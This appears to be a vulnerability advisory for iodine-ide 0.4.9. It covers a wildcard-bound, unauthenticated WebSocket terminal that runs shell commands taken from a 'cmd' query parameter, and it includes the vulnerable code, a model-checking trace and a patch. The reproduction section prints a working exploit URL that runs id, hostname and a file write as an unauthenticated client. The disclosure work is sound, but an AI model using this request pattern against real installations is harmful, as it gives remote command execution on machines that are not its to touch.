# Iodine IDE 0.4.9 exposes an unauthenticated WebSocket terminal that spawns arbitrary shell commands

`iodine-ide@0.4.9` (latest npm release, published 2026-12-12) starts its HTTP server with `server.listen(PORT)` and no host, so it listens on every interface while printing `http://localhost:<port>`. Any network client can open a WebSocket to `/terminal?cmd=<command>` without credentials or an allowed `Origin`. The server parses `cmd` and passes it to `node-pty` as `['-c', cmd]`, executing the command as the user running Iodine and streaming the output back over the socket.

## The bug

The installed `iodine-ide@0.4.9` server at `server/dist/index.js:23` calls `server.listen(PORT, ...)` without a host argument:

```js
const PORT = Number(process.env.PORT) || 3001;
...
server.listen(PORT, () => {
  console.log(`Iodine server running at http://localhost:${PORT}`);
});
```

Node binds wildcard interfaces when no host is supplied, so the listener is reachable from the network despite the `localhost` log line. `server/dist/terminal.js:75-81` accepts every `/terminal` WebSocket upgrade with no authentication, cookie check, `Origin` validation or `Host` validation:

```js
server.on("upgrade", (req, socket, head) => {
  const url = new URL(req.url, "http://localhost");
  if (url.pathname !== "/terminal") return;
  wss.handleUpgrade(req, socket, head, (ws) => {
    wss.emit("connection", ws, req);
  });
});
```

In the connection handler (`terminal.js:95-118`), the query parameters `cwd` and `cmd` are read from the upgrade URL. On POSIX, `cmd` is passed directly to the shell:

```js
const cmdParam = url.searchParams.get('cmd');
...
args = cmdParam ? ['-c', cmdParam] : [];
spawnWithRetry(shell, args, { name: 'xterm-256color', cols: 80, rows: 24, cwd, env: process.env })
```

A fresh `iodine-ide@0.4.9` install was started on non-loopback `172.31.2.11:33227`. An unauthenticated WebSocket with `Origin: http://attacker.invalid` executed `id`, `hostname` and wrote a marker file, then returned the PTY output:

```console
$ IODINE_PACKAGE_DIR=…/node_modules/iodine-ide node audit/repro/iodine-ide-ws-terminal-rce.mjs
iodine-ide=0.4.9 listener=http://172.31.2.11:33227
healthStatus=200 body={"ok":true}
=== unauthenticated WebSocket terminal with attacker Origin ===
websocketOpen=ws://172.31.2.11:33227/terminal?cmd=id%3B%20hostname%3B%20echo%20REMOTE_WRITE_BY_WS%20%3E%20%2Ftmp%2Fiodine-ide-repro-IRJivM%2Frce-proof.txt
messageOutput="uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),24(cdrom),27(sudo),30(dip),105(lxd),987(docker)\r\n"
messageOutput="personal-sf\r\n"
message={"type":"exit","code":0}
markerExists=true
markerContent="REMOTE_WRITE_BY_WS\n"
```

OSV returns `{}` for `iodine-ide@0.4.9`, npm reports `0.4.9` as `latest`, and the upstream `main` repository still has `server.listen(PORT)` in `server/src/index.ts:22` and the unguarded upgrade handler in `server/src/terminal.ts:44-50`. No upstream advisory or fix was found on 2026-12-18.

Preconditions and packaging caveats: the Iodine server must be running and reachable over the network (default port 3001, wildcard bind). The published tarball has packaging defects: its `package.json` declares `postinstall: node scripts/postinstall.mjs` but the tarball omits `scripts/`, so installation needs `--ignore-scripts`; `server/dist/services/commandApproval/normalize.js:10` requires `shell-quote`, which is not declared in `package.json` and must be present; and `node-pty` must be built for the running Node version. The source repository has the workspace dependencies, and the service starts after those dependency steps. These caveats are why the full proof uses a fresh exact `0.4.9` install with the missing dependency supplied.

CVSS 3.1 is **9.8** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`): a single unauthenticated WebSocket request executes arbitrary commands as the server user, with no user interaction and no scope change. It is not 10.0 because commands run as the same OS user as the IDE, not in a separate security scope.

## The model

The terminal WebSocket must require an authenticated client before spawning a command shell. The invariant: a terminal command only runs on an authenticated connection.

```ts
let serverStarted = false;
let requestAuthenticated = false;
let terminalAccepted = false;
let shellSpawned = false;
let commandExecuted = false;

export function startServer(): void {
  if (serverStarted) return;
  serverStarted = true;
}

export function acceptWebSocketUpgrade(): void {
  if (!serverStarted || terminalAccepted) return;
  terminalAccepted = true;
}

export function spawnShellWithQueryCommand(): void {
  if (!terminalAccepted || shellSpawned) return;
  shellSpawned = true;
}

export function executeCommand(): void {
  if (!shellSpawned || commandExecuted) return;
  commandExecuted = true;
}

export function terminalCommandRequiresAuthentication(): boolean {
  return !commandExecuted || requestAuthenticated;
}
```

## What TLA-ts found

```text
Error: Invariant terminalCommandRequiresAuthentication is violated.

State 1: <Initial predicate>
/\ serverStarted = FALSE
/\ requestAuthenticated = FALSE
/\ terminalAccepted = FALSE
/\ shellSpawned = FALSE
/\ commandExecuted = FALSE

State 2: <startServer()>
/\ serverStarted = TRUE
/\ requestAuthenticated = FALSE
/\ terminalAccepted = FALSE
/\ shellSpawned = FALSE
/\ commandExecuted = FALSE

State 3: <acceptWebSocketUpgrade()>
/\ serverStarted = TRUE
/\ requestAuthenticated = FALSE
/\ terminalAccepted = TRUE
/\ shellSpawned = FALSE
/\ commandExecuted = FALSE

State 4: <spawnShellWithQueryCommand()>
/\ serverStarted = TRUE
/\ requestAuthenticated = FALSE
/\ terminalAccepted = TRUE
/\ shellSpawned = TRUE
/\ commandExecuted = FALSE

State 5: <executeCommand()>
/\ serverStarted = TRUE
/\ requestAuthenticated = FALSE
/\ terminalAccepted = TRUE
/\ shellSpawned = TRUE
/\ commandExecuted = TRUE
```

## The fix

Bind loopback by default and validate the WebSocket `Origin`; deployments that intentionally expose the IDE over a network still need real authentication before accepting `/terminal`:

```diff
--- a/server/src/index.ts
+++ b/server/src/index.ts
@@ -19,6 +19,7 @@
 server.timeout = 0;
 server.requestTimeout = 0;

-server.listen(PORT, () => {
-  console.log(`Iodine server running at http://localhost:${PORT}`);
+const host = process.env.HOST || '127.0.0.1';
+server.listen(PORT, host, () => {
+  console.log(`Iodine server running at http://${host}:${PORT}`);
 });
--- a/server/src/terminal.ts
+++ b/server/src/terminal.ts
@@ -43,6 +43,11 @@ export function setupTerminalWebSocket(server: Server): void {
   server.on('upgrade', (req, socket, head) => {
     const url = new URL(req.url!, 'http://localhost');
     if (url.pathname !== '/terminal') return; // other paths handled by their own upgrade listeners
+    const origin = req.headers.origin;
+    if (origin && !/^https?:\/\/(localhost|127\.0\.0\.1)(:\d+)?$/.test(origin)) {
+      socket.destroy();
+      return;
+    }
     wss.handleUpgrade(req, socket as never, head, (ws) => {
       wss.emit('connection', ws, req);
     });
```
